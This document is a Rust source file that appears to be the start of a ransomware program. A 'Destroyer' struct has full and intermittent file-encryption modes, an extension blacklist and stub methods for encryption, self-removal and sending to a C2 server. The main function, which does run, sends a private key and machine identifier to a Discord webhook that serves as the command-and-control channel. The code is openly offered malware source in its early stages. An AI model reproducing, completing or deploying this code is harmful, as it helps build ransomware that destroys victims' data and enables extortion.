// #![windows_subsystem = "windows"] // Uncomment to link as a GUI-subsystem PE (no console window) 

mod pkg;
mod c2;
use c2::discord::DiscordWebhook;
use std::{path::PathBuf};
use rand;
// use fluxencrypt::{Config, HybridCipher, env};
// use fluxencrypt::keys::{KeyPair, private_key, public_key};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EncryptionMode {
    Full, // Encrypt the entire file.
    PartialSmallChunks, // Partial (intermittent) encryption using small chunks.
    PartialLargeChunks, // Partial (intermittent) encryption using large chunks.
}

struct Destroyer {
    public_key : String,
    black_list_extensions : Vec<String>,
    encrypted_key_path : PathBuf,
}

impl Destroyer {
    fn new(public_key: String , encrypted_key_path: PathBuf) -> Result<Destroyer , String> {
        Ok(Destroyer { 
            public_key,
            black_list_extensions: pkg::black_list(),
            encrypted_key_path
        })
    }

    fn self_removing() {
        
    }

    fn encrypt() {

    }

    fn send_to_c2() {
        
    }
}

#[tokio::main]
async fn main() -> Result<(), String> {
    dotenvy::dotenv().ok();
    let url = std::env::var("DISCORD_WEBHOOK").map_err(|_| "DISCORD_WEBHOOK not set in .env".to_string())?;

    let webhook = DiscordWebhook::new(
        url,
        "private_key".to_string(),
        "machine_identifier".to_string(),
        "encryption_key_fingerprint".to_string()
    ).unwrap();

    webhook.send().unwrap();
    drop(webhook);

    tokio::time::sleep(
        std::time::Duration::from_secs(5)
    ).await;

    Ok(())
}
